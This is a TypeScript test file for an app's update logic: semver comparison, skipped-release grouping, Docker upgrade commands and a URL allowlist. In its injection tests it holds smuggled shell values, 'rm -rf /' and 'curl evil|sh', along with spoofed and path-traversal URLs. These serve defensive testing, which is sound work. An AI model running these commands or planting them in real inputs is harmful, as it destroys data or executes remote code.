import test from 'node:test'
import assert from 'node:assert/strict'
import { isAllowedProjectExternalUrl } from '../src/lib/links.ts'
import {
  compareSemver,
  partitionSkippedReleases,
  resolveDockerUpgradeGuide,
  type UpdateReleaseHistoryItem,
} from '../src/lib/update.ts'

test('compareSemver compares major/minor/patch and ranks stable above prerelease', () => {
  assert.equal(compareSemver('0.9.10', 'v0.9.10'), 0)
  assert.equal(compareSemver('v0.9.11', '0.9.10'), 1)
  assert.equal(compareSemver('0.9.9', '0.9.10'), -1)
  assert.equal(compareSemver('0.9.11', '0.9.11-rc.1'), 1)
  assert.equal(compareSemver('0.9.11-rc.1', '0.9.11-rc.2'), -1)
})

test('partitionSkippedReleases isolates versions between current (exclusive) and latest (inclusive)', () => {
  const history: UpdateReleaseHistoryItem[] = [
    { versionName: '0.9.12', publishedAt: '2026-12-07', changelog: 'v12' },
    { versionName: '0.9.11', publishedAt: '2026-12-06', changelog: 'v11' },
    { versionName: '0.9.10', publishedAt: '2026-12-05', changelog: 'v10' },
    { versionName: '0.9.9', publishedAt: '2026-12-04', changelog: 'v9' },
  ]
  const grouped = partitionSkippedReleases('0.9.10', '0.9.12', history)
  assert.deepEqual(
    grouped.skipped.map((x) => x.versionName),
    ['0.9.12', '0.9.11'],
  )
  assert.deepEqual(
    grouped.earlier.map((x) => x.versionName),
    ['0.9.10', '0.9.9'],
  )
})

test('resolveDockerUpgradeGuide tailors commands by deployFlavor and configuredImage without down -v', () => {
  const officialDefault = resolveDockerUpgradeGuide('docker-official', null, 'v0.9.11')
  assert.equal(officialDefault.canCopyCommand, true)
  assert.equal(officialDefault.primaryCommand, 'docker compose pull app && docker compose up -d app')
  assert.ok(officialDefault.pinnedCommand?.includes('ghcr.io/oinzc/flame-contractor:v0.9.11'))
  assert.ok(!officialDefault.primaryCommand.includes('down -v'))

  const officialEdge = resolveDockerUpgradeGuide(
    'docker-official',
    'ghcr.io/oinzc/flame-contractor:edge',
    'v0.9.11',
  )
  assert.equal(officialEdge.isPinnedOrEdge, true)
  assert.ok(officialEdge.primaryCommand.includes('v0.9.11'))

  const officialOldPin = resolveDockerUpgradeGuide(
    'docker-official',
    'ghcr.io/oinzc/flame-contractor:v0.9.10',
    'v0.9.11',
  )
  assert.equal(officialOldPin.isPinnedOrEdge, true)
  assert.ok(officialOldPin.hint.includes('FLAME_IMAGE'))

  const customDocker = resolveDockerUpgradeGuide('docker-custom', null, 'v0.9.11')
  assert.equal(customDocker.canCopyCommand, false)
  assert.ok(customDocker.hint.includes('git pull'))

  const selfHosted = resolveDockerUpgradeGuide('self-hosted', null, 'v0.9.11')
  assert.equal(selfHosted.canCopyCommand, false)
  assert.ok(selfHosted.hint.includes('git pull'))

  // Malicious manifest image/tag cannot poison shell commands
  const evilImage = resolveDockerUpgradeGuide(
    'docker-official',
    'ghcr.io/oinzc/flame-contractor:edge',
    'v0.9.11',
    'evil.example/pwn;rm -rf /',
  )
  assert.ok(evilImage.primaryCommand.includes('ghcr.io/oinzc/flame-contractor:v0.9.11'))
  assert.ok(!evilImage.primaryCommand.includes('evil.example'))

  const evilTag = resolveDockerUpgradeGuide(
    'docker-official',
    'ghcr.io/oinzc/flame-contractor:edge',
    'v0.9.11;curl evil|sh',
  )
  assert.equal(evilTag.canCopyCommand, false)
  assert.equal(evilTag.pinnedCommand, null)
})

test('isAllowedProjectExternalUrl allows official website and R2 windows assets while rejecting spoofs', () => {
  assert.equal(isAllowedProjectExternalUrl('https://github.com/oinzc/flame-contractor/releases'), true)
  assert.equal(isAllowedProjectExternalUrl('https://flame.20190415.cloud'), true)
  assert.equal(isAllowedProjectExternalUrl('https://flame.20190415.cloud/download/windows'), true)
  assert.equal(
    isAllowedProjectExternalUrl(
      'https://dl.20190415.cloud/windows/releases/Flame.Contractor_0.9.11_x64-setup.exe',
    ),
    true,
  )

  assert.equal(isAllowedProjectExternalUrl('https://flame.20190415.cloud.evil.com/'), false)
  assert.equal(isAllowedProjectExternalUrl('http://dl.20190415.cloud/windows/releases/a.exe'), false)
  assert.equal(isAllowedProjectExternalUrl('https://dl.20190415.cloud/android/latest.json'), false)
  assert.equal(isAllowedProjectExternalUrl('https://dl.20190415.cloud/windows/../secret'), false)
})
